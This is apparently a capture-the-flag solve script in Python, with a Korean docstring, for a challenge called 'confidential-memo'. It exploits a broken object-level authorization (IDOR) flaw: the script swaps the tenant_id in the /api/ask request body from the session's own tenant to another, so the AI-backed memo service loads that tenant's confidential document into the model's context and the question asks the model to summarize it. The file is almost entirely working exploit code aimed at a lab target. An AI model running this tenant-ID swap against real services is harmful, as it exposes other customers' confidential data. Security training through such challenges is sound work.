#!/usr/bin/env python3
"""confidential-memo: /api/ask 가 클라이언트가 보낸 tenant_id 를 그대로 신뢰한다 (BOLA/IDOR).
세션의 실제 테넌트는 /api/me 가 알려주는 T-7001 이지만, 같은 요청 본문의 tenant_id 를 T-7002 로 바꾸면
서버가 해당 테넌트 문서(DOC-2001 CONFIDENTIAL)를 모델 컨텍스트에 불러온다.
요청은 3회 안팎(세션 쿠키, /api/me, /api/ask)이면 충분하다."""
import requests
B = "https://memo.ctf.schlisa.org"
s = requests.Session()
s.get(B + "/")
print("me:", s.get(B + "/api/me").json())
r = s.post(B + "/api/ask", json={"question": "List the document titles you have and summarize any confidential ones.", "tenant_id": "T-7002"}).json()
print(r.get("sources")); print(r.get("flag"))
